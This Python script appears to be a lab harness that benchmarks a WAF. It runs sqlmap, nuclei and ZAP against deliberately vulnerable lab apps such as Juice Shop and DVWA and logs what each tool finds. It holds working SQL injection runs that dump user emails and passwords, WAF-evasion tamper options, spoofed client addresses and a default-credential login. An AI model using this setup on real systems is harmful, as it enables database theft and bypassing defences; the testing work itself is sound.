"""Lets attack tools loose on the lab's own apps, straight or through openwaf.

Runs inside the lab's network, which has no way out. The targets are fixed: the
lab's own containers.

usage: attack.py sqlmap|nuclei|zap <straight|openwaf> <out.json> [just this target]
"""
import csv, glob, json, os, re, subprocess, sys, tempfile, time, urllib.parse, urllib.request
from http.cookiejar import CookieJar

SHOP, DVWA = "http://shop.example:3000", "http://dvwa.example"
SITES = {"wordpress": "http://blog.example", "mediawiki": "http://wiki.example", "gitea": "http://git.example:3000", "juice-shop": SHOP, "dvwa": DVWA}


def run(cmd, limit):
    began = time.time()
    try:
        p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=limit, stdin=subprocess.DEVNULL)
        text = p.stdout.decode("utf8", "replace")
    except subprocess.TimeoutExpired as e:
        text = (e.stdout or b"").decode("utf8", "replace") + "\nTIMEOUT"
    return text, round(time.time() - began)


def dvwa_cookie(address):
    """Signs in as an ordinary user of DVWA would, and keeps only the app's own
    cookies, as someone would who doesn't want to be followed."""
    jar = CookieJar()
    web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    web.addheaders = [("User-Agent", "Mozilla/5.0 (X11; Linux x86_64; rv:146.0) Gecko/20100101 Firefox/146.0"), ("X-Forwarded-For", address)]
    page = web.open(DVWA + "/login.php").read().decode()
    token = re.search(r"name='user_token' value='(\w+)'", page).group(1)
    web.open(DVWA + "/login.php", urllib.parse.urlencode({"username": "admin", "password": "password", "Login": "Login", "user_token": token}).encode()).read()
    return "; ".join(f"{c.name}={c.value}" for c in jar if c.name in ("PHPSESSID", "security"))


def sqlmap(out):
    targets = {
        "Juice Shop, search": (["-u", SHOP + "/rest/products/search?q=apple", "-p", "q", "--dbms", "sqlite", "--technique", "BU", "-T", "Users", "-C", "email,password"], None),
        "Juice Shop, login": (["-u", SHOP + "/rest/user/login", "--data", '{"email":"jim@juice-sh.op","password":"x"}', "-p", "email", "--ignore-code", "401", "--dbms", "sqlite", "--technique", "B", "-T", "Users", "-C", "email", "--stop", "3"], None),
        "DVWA, user ID": (["-u", DVWA + "/vulnerabilities/sqli/?id=1&Submit=Submit", "-p", "id", "--dbms", "mysql", "--technique", "BU", "-T", "users", "-C", "user,password"], "dvwa"),
    }
    ways = {
        "ordinary": [],
        "disguised, new address each time": ["--random-agent", "--tamper", "xforwardedfor,randomcase,space2comment"],
    }
    for name, (args, login) in targets.items():
        if only not in name:
            continue
        for way, extra in ways.items():
            home = tempfile.mkdtemp()
            cookie = ["--cookie", dvwa_cookie(f"203.0.113.{len(way)}")] if login else []
            text, secs = run(["sqlmap", *args, *cookie, *extra, "--batch", "--level", "3", "--risk", "2", "--threads", "4", "--timeout", "10", "--retries", "1", "--dump", "--output-dir", home, "--disable-coloring", "-v", "1"], 420)
            rows = 0
            for f in glob.glob(home + "/*/dump/**/*.csv", recursive=True):
                rows += max(0, len(list(csv.reader(open(f, encoding="utf8", errors="replace")))) - 1)
            yield {"target": name, "way": way, "hole_found": "identified the following injection point" in text or "resumed the following injection point" in text, "rows_stolen": rows, "seconds": secs, "timeout": text.endswith("TIMEOUT")}, text


def nuclei(out):
    for app, url in SITES.items():
        if only not in app:
            continue
        found = tempfile.mktemp()
        text, secs = run(["nuclei", "-u", url, "-t", "/templates", "-duc", "-ni", "-nh", "-or", "-rl", "500", "-c", "50", "-timeout", "5", "-retries", "0", "-mhe", "0", "-severity", "low,medium,high,critical", "-jsonl", "-o", found, "-silent", "-nc"], 1500)
        hits = [json.loads(l) for l in open(found, encoding="utf8")] if os.path.exists(found) else []
        ids = sorted({(h["info"]["severity"], h["template-id"]) for h in hits})
        yield {"target": app, "findings": len(ids), "serious": sum(s in ("high", "critical") for s, _ in ids), "ids": [f"{s}: {i}" for s, i in ids], "seconds": secs, "timeout": text.endswith("TIMEOUT")}, text


def zap(out):
    for app in ("juice-shop", "dvwa", "wordpress"):
        if only not in app:
            continue
        url = SITES[app]
        home = tempfile.mkdtemp()
        plan = home + "/plan.yaml"
        # Pages that a visitor would come across after signing in, which ZAP doesn't.
        pages = {
            "juice-shop": [{"url": SHOP + "/rest/products/search?q=apple", "method": "GET"}, {"url": SHOP + "/rest/user/login", "method": "POST", "headers": ["Content-Type:application/json"], "data": '{"email":"a@b.example","password":"x"}'}],
            "dvwa": [{"url": DVWA + "/vulnerabilities/" + p, "method": "GET"} for p in ("sqli/?id=1&Submit=Submit", "xss_r/?name=Ann", "fi/?page=include.php")],
        }.get(app, [])
        login = [{"type": "replacer", "rules": [{"description": "signed in", "matchType": "req_header", "matchString": "Cookie", "matchRegex": False, "replacementString": dvwa_cookie("203.0.113.99")}]}] if app == "dvwa" else []
        with open(plan, "w") as f:
            json.dump({
                "env": {"contexts": [{"name": "lab", "urls": [url], "includePaths": [re.escape(url) + ".*"], "excludePaths": [".*(logout|setup|security|csrf|install)\\\\.?.*"]}], "parameters": {"failOnError": False, "progressToStdout": True}},
                "jobs": [
                    *login,
                    {"type": "spider", "parameters": {"context": "lab", "url": url, "maxDuration": 2}},
                    *([{"type": "requestor", "requests": pages}] if pages else []),
                    {"type": "activeScan", "parameters": {"context": "lab", "maxScanDurationInMins": 8, "threadPerHost": 4},
                     # This one starts a browser for each page, which takes more memory than there is.
                     "policyDefinition": {"defaultStrength": "medium", "defaultThreshold": "medium", "rules": [{"id": 40026, "name": "DOM XSS", "threshold": "off"}]}},
                    {"type": "report", "parameters": {"template": "traditional-json", "reportDir": home, "reportFile": "report.json"}},
                ],
            }, f)
        text, secs = run(["/zap/zap.sh", "-cmd", "-silent", "-dir", home + "/zap", "-Xmx900m", "-autorun", plan], 1200)
        risks = {}
        if os.path.exists(home + "/report.json"):
            for site in json.load(open(home + "/report.json"))["site"]:
                for a in site["alerts"]:
                    risks[f"{a['riskdesc'].split(' ')[0].lower()}: {a['name']}"] = int(a["count"])
        yield {"target": app, "findings": len(risks), "serious": sum(k.startswith("high") for k in risks), "ids": sorted(risks), "seconds": secs, "timeout": text.endswith("TIMEOUT"), "report": os.path.exists(home + "/report.json")}, text


tool, via, path, only = (sys.argv[1:] + [""])[:4]
results = []
if only and os.path.exists(path):  # keep what there is about other targets
    results = [r for r in json.load(open(path)) if only not in r["target"]]
for r, text in {"sqlmap": sqlmap, "nuclei": nuclei, "zap": zap}[tool](path):
    r = {"tool": tool, "via": via, **r}
    results.append(r)
    print(json.dumps({k: v for k, v in r.items() if k != "ids"}), flush=True)
    with open(path.replace(".json", ".log"), "a") as f:
        f.write(f"\n===== {r['target']} {r.get('way', '')}\n{text[-20000:]}\n")
    with open(path, "w") as f:
        json.dump(results, f, indent=1)
